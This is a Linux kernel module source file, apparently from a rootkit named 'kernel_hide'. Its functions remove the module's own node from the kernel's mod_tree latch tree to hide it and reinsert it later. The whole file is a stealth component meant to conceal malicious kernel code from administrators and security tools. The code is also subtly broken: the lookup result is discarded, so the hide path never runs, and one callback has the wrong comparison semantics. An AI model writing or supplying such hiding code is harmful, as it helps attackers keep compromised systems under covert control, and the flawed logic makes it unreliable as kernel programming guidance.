#include "hide_module.h"
#include <linux/latch_tree.h>
#include <linux/module.h>

static struct latch_tree_root *mod_tree_root = NULL;
static struct latch_tree_node *saved_mod_tree_node = NULL;
static bool modtree_hidden = false;

struct mod_tree_node {
    struct latch_tree_node node;
    struct module *mod;
};

static int mod_tree_less(struct latch_tree_node *a, struct latch_tree_node *b)
{
    struct mod_tree_node *mta = container_of(a, struct mod_tree_node, node);
    struct mod_tree_node *mtb = container_of(b, struct mod_tree_node, node);
    return (unsigned long)mta->mod->core_layout.base < (unsigned long)mtb->mod->core_layout.base;
}

static bool mod_tree_comp(void *key, struct latch_tree_node *node)
{
    struct module *mod = key;
    struct mod_tree_node *mtn = container_of(node, struct mod_tree_node, node);
    return (unsigned long)mod->core_layout.base < (unsigned long)mtn->mod->core_layout.base;
}

static const struct latch_tree_ops mod_tree_ops = {
    .less = mod_tree_less,
    .comp = mod_tree_comp,
};

extern struct latch_tree_root mod_tree;

int hide_module_modtree(void)
{
    struct module *mod = this_module_ptr;
    struct mod_tree_node *mtn;
    
    if (!mod || modtree_hidden)
        return 0;
    
    mod_tree_root = &mod_tree;
    
    if (!mod_tree_root->root[0].rb_node && !mod_tree_root->root[1].rb_node)
        return -ENOENT;
    
    mtn = NULL;
    latch_tree_find(mod, mod_tree_root, &mod_tree_ops);
    
    if (mtn) {
        saved_mod_tree_node = &mtn->node;
        latch_tree_erase(saved_mod_tree_node, mod_tree_root, &mod_tree_ops);
        modtree_hidden = true;
        pr_info("kernel_hide: Module removed from mod_tree (latch tree)\n");
        return 0;
    }
    
    pr_warn("kernel_hide: Module not found in mod_tree\n");
    return -ENOENT;
}

void restore_module_modtree(void)
{
    struct module *mod = this_module_ptr;
    struct mod_tree_node *mtn;
    
    if (!mod || !modtree_hidden || !saved_mod_tree_node)
        return;
    
    mtn = container_of(saved_mod_tree_node, struct mod_tree_node, node);
    
    latch_tree_insert(&mtn->node, mod_tree_root, &mod_tree_ops);
    
    modtree_hidden = false;
    pr_info("kernel_hide: Module restored in mod_tree\n");
}